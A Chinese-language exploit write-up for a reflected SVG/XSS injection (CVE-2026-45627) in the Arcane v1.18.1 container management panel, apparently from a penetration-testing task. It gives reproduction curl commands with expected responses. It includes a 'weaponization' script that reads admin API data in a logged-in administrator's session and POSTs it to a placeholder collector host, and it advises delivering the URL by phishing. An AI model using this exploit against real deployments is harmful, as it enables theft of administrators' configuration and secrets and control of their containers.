# Arcane v1.18.1 /api/app-images/logo — 未认证 SVG / XSS 注入（CVE-2026-45627）

## 一句话
`GET /api/app-images/logo?color=` 的 `color` 被服务端用 `strings.ReplaceAll` 直接替换进内嵌
`logo.svg` 的 `<style>` 块（`.st0{fill:<color>}`），零转义；响应 Content-Type 为
`image/svg+xml`。闭合 `<style>` 后可注入同源执行的 `<script>`。

## 前置条件
- 目标为 Arcane（Docker/容器管理面板）v1.18.1，OpenAPI 中该端点 `Security=[]`，**无需任何认证**即可访问。
- 利用方向是「反射型 XSS + 管理员交互」：需要诱导**已登录的管理员**在浏览器中**直接打开**恶意 URL
  （SVG 以 `image/svg+xml` 返回，只有直接导航访问才会执行内联脚本；用 `<img src>` 引用一般不执行）。
- 单看该请求本身不返回任何业务数据，不能当越权读取用。

## 复现步骤

### 1) 基线：确认 color 被拼进 SVG
```bash
curl --noproxy '*' -sS -D - 'http://<TARGET>:8807/api/app-images/logo?color=red'
```
预期：
```
HTTP/1.1 200 OK
Content-Type: image/svg+xml
...
<style id="style1" type="text/css">.st0{fill:red}</style>
```
说明 `color` 原样进入 `<style>` 内的 CSS 片段。

### 2) 注入：闭合 style 标签并落 `<script>`
```bash
curl --noproxy '*' -sS -D - -G 'http://<TARGET>:8807/api/app-images/logo' \
  --data-urlencode 'color=red}</style><script>alert(1)</script><style>.a{'
```
预期响应体：
```html
<style id="style1" type="text/css">.st0{fill:red}</style><script>alert(1)</script><style>.a{}</style>
```
`</style>` 闭合成功、`<script>alert(1)</script>` 原样出现在响应中 —— 注入成立。

### 3) 武器化（同源调用管理 API）
在已登录管理员的浏览器会话里，SVG 中的脚本与 Arcane 管理后台同源，可直接调管理 API，
例如读取 compose 文件 / `.env.global`、写应用模板、触发容器启停等。示例骨架：
```js
<script>
fetch('/api/...',{credentials:'include'})
  .then(r=>r.text())
  .then(t=>fetch('http://<COLLECTOR>/x',{method:'POST',body:t}));
</script>
```
把整条 URL 发给已登录管理员（钓鱼/站内消息/工单等），点击即执行。

## 判据
- 基线响应中 `fill:` 后面就是参数原值 → 存在拼接点。
- 注入响应中出现**未转义**的 `</style><script>`（或 `<script>alert(1)</script>`），
  且 `Content-Type: image/svg+xml` → 成立。
- 若返回的是转义后的 `&lt;/style&gt;`，或 color 被正则白名单（如仅 `#[0-9a-f]{3,8}` / 颜色名）校验 → 不成立。

## 常见失败原因
- 用 `<img src="...">` / `background-image` 引用：SVG 作为图片加载时脚本被浏览器禁止执行，
  必须**直接导航**到该 URL（地址栏/超链接/302 跳转）。
- `Content-Disposition: attachment` 或 `X-Content-Type-Options: nosniff` + 非 `image/svg+xml`
  会导致浏览器不解析；本版本实测是 `image/svg+xml` 内联渲染。
- 参数经 `--data-urlencode` 之外的方式手工拼接时 `&`、`#` 未编码，payload 被截断。
- 目标版本 > v1.18.1 或已打补丁（color 做了转义/白名单）时返回的是被转义内容。

## 备注
- 这是本任务里**唯一实测可复现的未认证漏洞**；价值在于「未认证可达 + 同源执行 + 管理员会话上下文」，
  而非直接数据外带。
- 同一 `/api/app-images/*` 家族其它图片参数（如需生成图标/背景色的接口）值得同样按「原样拼进
  SVG/HTML 模板」的模式复测。
